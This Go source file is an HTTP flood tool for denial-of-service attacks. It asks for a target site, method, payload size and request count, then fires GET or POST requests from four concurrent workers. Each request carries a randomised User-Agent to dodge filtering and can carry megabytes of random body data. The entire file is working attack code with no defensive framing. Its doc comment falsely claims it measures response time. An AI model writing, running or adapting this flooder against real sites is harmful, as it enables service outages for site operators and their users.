package httpFlood

import (
	"bytes"
	"crypto/rand"
	"fmt"
	"net/http"
	"sync"

	"github.com/corpix/uarand"
)

var wg sync.WaitGroup

// HTTPFlood is a function that sends a request to the specified URL
// and returns the response time in milliseconds
func HTTPflood() {
	// Read in the website, request method, and size of the request body
	var website string
	var reqMethod string
	var size int
	var numRequests int
	fmt.Print("Enter the website: ")
	fmt.Scanln(&website)
	fmt.Print("Enter the request method (GET or POST): ")
	fmt.Scanln(&reqMethod)
	if reqMethod == "POST" {
		fmt.Print("Enter the size of the request body in MB: ")
		fmt.Scanln(&size)
	}
	fmt.Print("Enter the number of requests: ")
	fmt.Scanln(&numRequests)

	// Generate a random request body with the specified size
	body := generateRandomBody(size)
	// create a goroutine for each request

	// divide numrequests by four
	workload := numRequests / 4

	// loop 4 times
	for i := 0; i < 4; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			// loop workload times
			for j := 0; j < workload; j++ {
				requestFlood(reqMethod, website, body)
			}
		}()
	}
	wg.Wait()
}

func requestFlood(reqMethod string, website string, body *bytes.Buffer) {
	// Make the HTTP request
	var err error
	client := &http.Client{}
	if reqMethod == "GET" {
		req, err := http.NewRequest("GET", website, nil)
		if err != nil {
			fmt.Println(err)
			return
		}
		req.Header.Set("User-Agent", uarand.GetRandom())

		resp, err := client.Do(req)
		if err != nil {
			fmt.Println(err)
			return
		}
		defer resp.Body.Close()

		// Print the response status and body
		fmt.Println("Response status:", resp.Status)
	} else if reqMethod == "POST" {
		req, err := http.NewRequest("POST", website, body)
		if err != nil {
			fmt.Println(err)
			return
		}
		//resp, err = http.Post(website, "application/x-www-form-urlencoded", body)
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		req.Header.Set("User-Agent", uarand.GetRandom())

		resp, err := client.Do(req)
		if err != nil {
			fmt.Println(err)
			return
		}

		defer resp.Body.Close()

	} else {
		fmt.Println("Error: Invalid request method")
		return
	}
	if err != nil {
		fmt.Println(err)
		return
	}
}

// Generates a random request body with the specified size in MB
func generateRandomBody(size int) *bytes.Buffer {
	// Calculate the number of bytes needed for the body
	numBytes := size * 1024 * 1024

	// Generate a random string of the required length
	bodyStr := generateRandomString(numBytes)

	resp := bytes.NewBuffer([]byte(bodyStr))

	return resp
}

// Generates a random string with the specified number of bytes
func generateRandomString(numBytes int) string {
	randBytes := make([]byte, numBytes)
	_, err := rand.Read(randBytes)
	if err != nil {
		fmt.Println(err)
		return ""
	}
	return string(randBytes)
}
